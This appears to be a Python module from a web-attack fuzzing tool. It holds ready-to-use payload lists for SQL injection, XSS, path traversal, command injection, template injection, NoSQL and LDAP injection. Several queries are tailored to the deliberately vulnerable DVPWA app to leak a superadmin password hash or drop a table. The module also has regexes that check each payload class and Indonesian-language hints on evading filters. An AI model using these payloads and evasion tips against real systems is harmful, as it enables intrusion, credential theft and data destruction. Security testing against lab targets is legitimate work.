import re

BASE_PAYLOADS = {
    "sqli": [
        "' OR '1'='1",
        "' OR 1=1--",
        "admin'--",
        "' UNION SELECT NULL--",
        "1' AND '1'='1",
    ],
    "dvpwa_sqli": [
        "test') --",
        "x'); SELECT CAST('sqli-proof' AS INTEGER); --",
        "x'); SELECT CAST((SELECT username FROM users LIMIT 1) AS INTEGER); --",
        "x'); SELECT CAST((SELECT pwd_hash FROM users WHERE username='superadmin') AS INTEGER); --",
        "x'); DROP TABLE IF EXISTS sqli_probe_test; --",
        "x') OR ('1'='1",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "\"><script>alert(document.cookie)</script>",
        "javascript:alert(1)",
    ],
    "path_traversal": [
        "../../../../etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "....//....//etc/passwd",
        "/etc/passwd",
    ],
    "cmd_injection": [
        "; whoami",
        "| cat /etc/passwd",
        "&& id",
        "`id`",
        "$(whoami)",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "{{config.items()}}",
        "{% for x in ().__class__.__base__.__subclasses__() %}{{x}}{% endfor %}",
    ],
    "nosql_injection": [
        '{"$ne": null}',
        '{"$gt": ""}',
        "admin' || '1'=='1",
        '{"$where": "1==1"}',
    ],
    "ldap_injection": [
        "*)(uid=*))(|(uid=*",
        "*)(|(password=*))",
        "admin)(&)",
    ],
}

VALIDATION_PATTERNS = {
    "sqli": re.compile(r"('|--|OR\s+1=1|UNION|SELECT)", re.IGNORECASE),
    "dvpwa_sqli": re.compile(r"(--|;|'\)|CAST|SELECT|UNION|OR\s+['\"]?1['\"]?\s*=\s*['\"]?1)", re.IGNORECASE),
    "xss": re.compile(r"(<script|onerror|onload|javascript:|<svg|<img)", re.IGNORECASE),
    "path_traversal": re.compile(r"(\.\./|%2e%2e|etc/passwd|\.\.%2f)", re.IGNORECASE),
    "cmd_injection": re.compile(r"(;|\||&&|whoami|cat\s+/etc|\$\(|`)", re.IGNORECASE),
    "ssti": re.compile(r"(\{\{|\$\{|__class__|__subclasses__|%\})", re.IGNORECASE),
    "nosql_injection": re.compile(r"(\$ne|\$gt|\$where|\|\|)", re.IGNORECASE),
    "ldap_injection": re.compile(r"(\*\)|\(\||uid=\*)", re.IGNORECASE),
}

EVASION_HINTS = {
    "sqli": "Coba variasi encoding, komentar inline (/**/), case-mixing (SeLeCt), atau boolean-based blind.",
    "dvpwa_sqli": (
        "Target menyisipkan input mentah ke: INSERT INTO students (name) VALUES ('<input>'). "
        "Payload harus menutup quote dengan benar lalu comment-out sisa query dengan --, "
        "atau pakai stacked query (;) untuk statement tambahan. Field pemisah form adalah '&' dan ';', "
        "jadi hindari asumsi soal encoding HTTP — fokus ke struktur SQL-nya saja."
    ),
    "xss": "Coba event handler selain onerror/onload, HTML entity encoding, atau tanpa tag <script> (mis. <svg>, <body onpageshow=...>).",
    "path_traversal": "Coba double URL-encoding, null byte, atau variasi jumlah '../'.",
    "cmd_injection": "Coba pemisah selain ';' seperti '|', '&&', backtick, atau $() substitution.",
    "ssti": "Coba syntax engine template berbeda (Jinja2 vs Twig vs Smarty) dan class traversal Python.",
    "nosql_injection": "Coba operator MongoDB lain seperti $regex, $exists, atau array injection.",
    "ldap_injection": "Coba wildcard filter LDAP berbeda atau null attribute injection.",
}
